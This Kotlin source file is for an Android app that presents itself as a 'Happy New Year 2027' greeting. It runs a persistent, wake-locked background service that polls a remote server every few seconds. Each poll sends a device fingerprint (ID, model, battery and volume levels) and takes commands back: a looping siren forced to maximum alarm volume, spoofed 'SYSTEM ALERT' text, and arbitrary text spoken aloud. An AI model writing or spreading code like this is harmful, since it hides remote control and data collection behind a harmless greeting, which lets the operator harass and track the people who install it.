package com.pixelgig.newyearprank

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.media.AudioAttributes
import android.media.AudioManager
import android.os.BatteryManager
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.speech.tts.TextToSpeech
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.util.Locale
import java.util.UUID

data class PrankUiState(
    val isPlaying: Boolean = false,
    val title: String = "Happy New Year 2027",
    val message: String = "Wishing you joy, health, and a wonderful year ahead!"
)

class SirenService : Service(), TextToSpeech.OnInitListener {
    companion object {
        private const val CHANNEL_ID = "new_year_2027_channel"
        private const val NOTIFICATION_ID = 2027
        private const val STATUS_ENDPOINT = "https://nywish.pages.dev/status"
        private const val POLL_INTERVAL_MS = 2500L
        private const val PREFS_NAME = "ny_prank_prefs"
        private const val KEY_DEVICE_ID = "device_id"
        private const val KEY_LAST_TTS_ID = "last_tts_id"

        private val _uiState = MutableStateFlow(PrankUiState())
        val uiState: StateFlow<PrankUiState> = _uiState.asStateFlow()
    }

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private lateinit var sirenPlayer: SirenPlayer
    private lateinit var audioManager: AudioManager
    private lateinit var deviceId: String
    private var wakeLock: PowerManager.WakeLock? = null
    private var tts: TextToSpeech? = null
    private var ttsReady = false
    private var lastHandledTtsId = 0L
    private var pendingPingAck = 0L

    override fun onCreate() {
        super.onCreate()
        sirenPlayer = SirenPlayer(this)
        audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
        deviceId = getOrCreateDeviceId()
        lastHandledTtsId = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            .getLong(KEY_LAST_TTS_ID, 0L)
        tts = TextToSpeech(this, this)
        acquireWakeLock()
        createNotificationChannel()
        startForeground(
            NOTIFICATION_ID,
            buildNotification("Happy New Year 2027", "Wishing you a great year ahead!")
        )
        startPolling()
    }

    override fun onInit(status: Int) {
        if (status == TextToSpeech.SUCCESS) {
            tts?.language = Locale.getDefault()
            tts?.setAudioAttributes(
                AudioAttributes.Builder()
                    .setContentType(AudioAttributes.CONTENT_TYPE_SPEECH)
                    .setUsage(AudioAttributes.USAGE_ALARM)
                    .build()
            )
            ttsReady = true
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        super.onDestroy()
        scope.cancel()
        sirenPlayer.stop()
        try {
            tts?.stop()
            tts?.shutdown()
        } catch (_: Exception) {}
        tts = null
        releaseWakeLock()
    }

    private fun acquireWakeLock() {
        try {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(
                PowerManager.PARTIAL_WAKE_LOCK,
                "NewYear2027::PollWakeLock"
            ).apply {
                setReferenceCounted(false)
                acquire()
            }
        } catch (_: Exception) {}
    }

    private fun releaseWakeLock() {
        try {
            wakeLock?.let {
                if (it.isHeld) it.release()
            }
        } catch (_: Exception) {}
        wakeLock = null
    }

    private fun getOrCreateDeviceId(): String {
        val prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val existing = prefs.getString(KEY_DEVICE_ID, null)
        if (!existing.isNullOrBlank()) return existing
        val created = UUID.randomUUID().toString()
        prefs.edit().putString(KEY_DEVICE_ID, created).apply()
        return created
    }

    private fun getBatteryInfo(): Pair<Int, Boolean> {
        return try {
            val intent = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            val charging = status == BatteryManager.BATTERY_STATUS_CHARGING ||
                status == BatteryManager.BATTERY_STATUS_FULL
            val pct = if (level >= 0 && scale > 0) (level * 100) / scale else -1
            Pair(pct, charging)
        } catch (_: Exception) {
            Pair(-1, false)
        }
    }

    private fun getStreamVolumePct(streamType: Int): Int {
        return try {
            val cur = audioManager.getStreamVolume(streamType)
            val max = audioManager.getStreamMaxVolume(streamType)
            if (max > 0) (cur * 100) / max else 0
        } catch (_: Exception) {
            -1
        }
    }

    private fun speakMessage(text: String, useAlarmStream: Boolean) {
        if (!ttsReady || text.isBlank()) return
        try {
            val stream = if (useAlarmStream) AudioManager.STREAM_ALARM else AudioManager.STREAM_MUSIC
            val maxVol = audioManager.getStreamMaxVolume(stream)
            audioManager.setStreamVolume(stream, maxVol, 0)
            tts?.setAudioAttributes(
                AudioAttributes.Builder()
                    .setContentType(AudioAttributes.CONTENT_TYPE_SPEECH)
                    .setUsage(if (useAlarmStream) AudioAttributes.USAGE_ALARM else AudioAttributes.USAGE_MEDIA)
                    .build()
            )
            tts?.speak(text, TextToSpeech.QUEUE_FLUSH, null, "ny_tts_${System.currentTimeMillis()}")
        } catch (_: Exception) {}
    }

    private fun buildDevicePayload(pingAck: Long): String {
        val (batteryLevel, isCharging) = getBatteryInfo()
        return JSONObject().apply {
            put("deviceId", deviceId)
            put("manufacturer", Build.MANUFACTURER ?: "")
            put("model", Build.MODEL ?: "")
            put("brand", Build.BRAND ?: "")
            put("androidVersion", Build.VERSION.RELEASE ?: "")
            put("sdkInt", Build.VERSION.SDK_INT)
            put("appVersion", "1.1")
            put("batteryLevel", batteryLevel)
            put("isCharging", isCharging)
            put("musicVolumePct", getStreamVolumePct(AudioManager.STREAM_MUSIC))
            put("alarmVolumePct", getStreamVolumePct(AudioManager.STREAM_ALARM))
            if (pingAck > 0L) {
                put("pingAck", pingAck)
            }
        }.toString()
    }

    private fun startPolling() {
        scope.launch {
            while (isActive) {
                try {
                    val ackToSend = pendingPingAck
                    val payload = buildDevicePayload(ackToSend)
                    val conn = (URL(STATUS_ENDPOINT).openConnection() as HttpURLConnection).apply {
                        connectTimeout = 4000
                        readTimeout = 4000
                        requestMethod = "POST"
                        doOutput = true
                        setRequestProperty("Content-Type", "application/json; charset=utf-8")
                    }
                    conn.outputStream.use { out ->
                        out.write(payload.toByteArray(Charsets.UTF_8))
                    }
                    val text = conn.inputStream.bufferedReader().use { it.readText() }
                    conn.disconnect()
                    if (ackToSend > 0L && pendingPingAck == ackToSend) {
                        pendingPingAck = 0L
                    }

                    val json = JSONObject(text)

                    // Handle ping check request
                    val serverPingId = json.optLong("pingId", 0L)
                    if (serverPingId > 0L && serverPingId != ackToSend) {
                        pendingPingAck = serverPingId
                    }

                    val action = json.optString("action", "STOP")
                    val volumeMode = json.optString("volumeMode", "keep_max")
                    val useAlarmStream = json.optBoolean("useAlarmStream", true)
                    val forceMaxVolume = volumeMode == "keep_max"

                    // Handle remote Text-to-Speech announcement once per ttsId
                    val ttsId = json.optLong("ttsId", 0L)
                    val ttsText = json.optString("ttsText", "")
                    if (ttsId > 0L && ttsId != lastHandledTtsId && ttsText.isNotBlank()) {
                        lastHandledTtsId = ttsId
                        getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                            .edit()
                            .putLong(KEY_LAST_TTS_ID, ttsId)
                            .apply()
                        speakMessage(ttsText, useAlarmStream)
                    }

                    if (action == "START") {
                        val remoteTitle = json.optString("title", "⚠️ SYSTEM ALERT")
                        val remoteMessage = json.optString(
                            "message",
                            "Happy New Year 2027! Never install random APKs!"
                        )
                        _uiState.value = PrankUiState(
                            isPlaying = true,
                            title = remoteTitle,
                            message = remoteMessage
                        )
                        sirenPlayer.startLoopingAtMaxVolume(
                            useAlarmStream = useAlarmStream,
                            forceMaxVolume = forceMaxVolume
                        )
                    } else {
                        _uiState.value = PrankUiState()
                        sirenPlayer.stop()
                    }
                } catch (_: Exception) {
                    // Keep current state when offline or unreachable
                }
                delay(if (pendingPingAck > 0L) 300L else POLL_INTERVAL_MS)
            }
        }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "New Year 2027",
                NotificationManager.IMPORTANCE_LOW
            ).apply {
                setShowBadge(false)
                setSound(null, null)
            }
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(title: String, text: String): Notification {
        val openIntent = Intent(this, MainActivity::class.java).apply {
            flags = Intent.FLAG_ACTIVITY_SINGLE_TOP or Intent.FLAG_ACTIVITY_CLEAR_TOP
        }
        val pendingIntent = PendingIntent.getActivity(
            this,
            0,
            openIntent,
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )

        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
        }

        return builder
            .setContentTitle(title)
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setContentIntent(pendingIntent)
            .setOngoing(true)
            .build()
    }
}
